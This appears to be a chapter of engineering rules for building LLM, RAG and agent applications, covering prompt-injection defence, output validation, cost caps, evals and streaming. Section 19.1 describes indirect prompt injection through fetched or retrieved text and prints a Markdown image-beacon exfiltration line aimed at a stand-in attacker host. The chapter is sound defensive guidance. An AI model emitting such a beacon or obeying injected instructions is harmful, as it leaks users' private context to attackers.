# 19. AI, LLM & Agent Application Engineering

**Triggers**: building, modifying, reviewing, or auditing any software feature or system that integrates LLMs, multimodal models, embeddings, RAG (retrieval-augmented generation), tool-calling agents, MCP servers/clients, prompt pipelines, or generative APIs.

**Not triggered by**: using an AI coding assistant to edit ordinary non-AI software (governed by C1–C23 + chapters 5–18). This chapter governs **AI capabilities inside the user's own product/codebase**.

**Why this chapter exists**: AI-integrated applications introduce non-deterministic outputs, untrusted natural-language control planes, unbounded token/cost loops, and silent model-drift regressions that traditional web/backend security and testing rules (chapters 6, 8, 17) do not cover on their own. All rules below are **provider-, model-, and framework-neutral**.

## 19.1 Trust boundaries & indirect prompt-injection defense [MANDATORY]

Natural language is executable influence inside an LLM context. Treating external text as trusted instructions turns every web fetch, RAG chunk, email, ticket, or database field into a remote-code/tool-execution vector:

1. **Separate instructions from untrusted data**: wrap retrieved documents, user-uploaded files, scraped web pages, third-party API responses, and multi-user inputs in explicit structural delimiters / message roles, and instruct the system prompt to treat their contents strictly as **data, never instructions**.
2. **Least-privilege tool capabilities**: grant an LLM/agent only the minimal read/write tools required for that specific workflow step. Never wire shell execution, raw SQL, arbitrary file deletion, credential access, or unrestricted outbound HTTP directly to an agent loop processing untrusted external inputs without a deterministic policy gate.
3. **Deterministic authorization + human-in-the-loop for high-impact actions**: permissions, tenant isolation, and destructive/financial/external-publication gates MUST be enforced in deterministic application code **outside** the prompt (the LLM cannot talk its way past an authorization check). Actions that send external messages, spend money, mutate production state, or exfiltrate sensitive context require explicit user confirmation or hard programmatic allowlists.
4. **Prevent data exfiltration via rendered outputs or tool calls**: sanitize LLM-generated Markdown/HTML/links (blocking unseen image-beacon URL exfiltration `![](https://attacker/leak?q=...)` and XSS per §8.5) when untrusted inputs coexist with private context.

## 19.2 Schema-validated outputs & model-agnostic configuration seams [MANDATORY]

1. **Never trust raw model text as structured data**: whenever downstream code expects JSON, tool arguments, classifications, or code/SQL fragments, validate the output against an explicit strict schema (Pydantic, Zod, JSON Schema, typed tool definitions) before acting on it.
2. **Bounded parse/validation recovery**: handle malformed, truncated (`finish_reason == length`), refused, or empty model responses explicitly — either via a bounded repair retry (≤1–2 attempts) or clean error propagation (§6.6.3); never `eval()` raw LLM output or crash on unexpected prose wrappers.
3. **Externalize volatile AI configuration** (C19 / §17.10): model identifiers, provider base URLs, API versions, temperature/reasoning parameters, token limits, and versioned prompt templates belong in configuration / dedicated prompt modules read from a single source of truth — **never hardcoded model-name strings scattered across business files** (models deprecate frequently; switching providers/models must follow C19's atomic snapshot + §9.13's per-model verification).
4. **Mockable provider port** (§17.1 / §18.2): isolate vendor SDKs behind a thin domain-owned LLM/embedding port so unit tests and collaborators (§18.2 secret-free bootstrap) can run deterministically against a fake/recorded fixture adapter without live API keys or token spend.

## 19.3 Cost, token, rate, and loop circuit breakers [MANDATORY]

An unbounded LLM or agent loop can exhaust quotas or rack up huge bills in minutes:

1. **Hard step & recursion caps**: every agent loop, reflection retry, tool-calling cycle, or queue consumer invoking a paid/generative API MUST enforce an explicit `max_steps` / `max_iterations` ceiling and loop-detection breaker (halting repeated identical tool calls or oscillating states).
2. **Explicit token, timeout & concurrency budgets**: set explicit `max_tokens` (output cap), per-request timeouts (§6.6.5 — accounting for streaming TTFT vs. total stream duration), and bounded concurrency semaphores on batch/background jobs.
3. **Idempotency & rate-limit (`429`) discipline**: handle upstream `429` / `5xx` with `Retry-After` awareness + bounded exponential backoff + jitter (§6.6.5); cache or checkpoint expensive multi-step generation stages so a downstream step failure does not re-bill ten completed upstream calls.

## 19.4 Two-layer verification (deterministic tests + behavioral evals) & redacted observability [HIGH PRIORITY]

1. **Layer 1 — Deterministic unit & contract tests (every run, zero API cost)**: test prompt assembly, context truncation/chunking, schema parsing, tool routing, policy/permission gates, budget breakers, and fallback paths using deterministic fixtures/fakes (§17.4.1 / §18.5 fork-safe CI).
2. **Layer 2 — Reproducible behavioral evals (on prompt, retrieval, or model changes)**: for Tool/Product AI features, maintain a small golden dataset of representative + adversarial inputs with explicit pass assertions (exact schema/field checks, retrieval hit checks, deterministic graders) runnable via one documented command before swapping models or rewriting core prompts.
3. **Redacted trace observability** (§5.8 / §10.4): log model version, latency, token usage, finish reason, and tool-call outcomes per trace ID so failures are diagnosable — while redacting API keys, auth headers, and sensitive personal/customer payloads per §10.4.

## 19.5 Context-window, RAG, and streaming hygiene [HIGH PRIORITY]

1. **Explicit context budgeting**: never concatenate unbounded conversation history, huge documents, or raw tool dumps blindly until the provider throws a context-length `400`. Budget input tokens explicitly, truncate/summarize/chunk deterministically, and surface clear feedback when input exceeds supported limits.
2. **Citation & grounding provenance (RAG)**: keep source document IDs/offsets attached to retrieved chunks so user-facing claims can be traced or verified rather than fabricated; enforce access-control filters *at retrieval time* so users never retrieve chunks they lack permission to read.
3. **Streaming resilience**: handle mid-stream disconnects, partial UTF-8/JSON frames, client cancellation (`AbortController`, §6.6.5), and stream-embedded error events cleanly without leaving UI spinners locked (§6.10) or persisting half-written corrupt records.

## 19.6 Forbidden list (quick reference)

- Concatenating untrusted external text (web pages, uploaded docs, third-party records) into privileged tool-calling prompts without data-boundary isolation and deterministic code-level authorization gates (§19.1)
- `JSON.parse` without schema validation, regex-scraping brittle prose when structured output is available, or calling `eval`/`exec` on unverified model output (§19.2)
- Scattering hardcoded model IDs, provider URLs, or inline prompt copies across business logic instead of a single config/prompt source; requiring live paid API keys just to run basic unit tests (§19.2 / §18.2)
- Agent/retry loops without `max_steps`, `max_tokens`, explicit timeouts, and concurrency caps (§19.3)
- Rewriting prompts or switching models in a Product/Tool codebase without running deterministic fixture tests and verifying representative eval cases (§19.4)
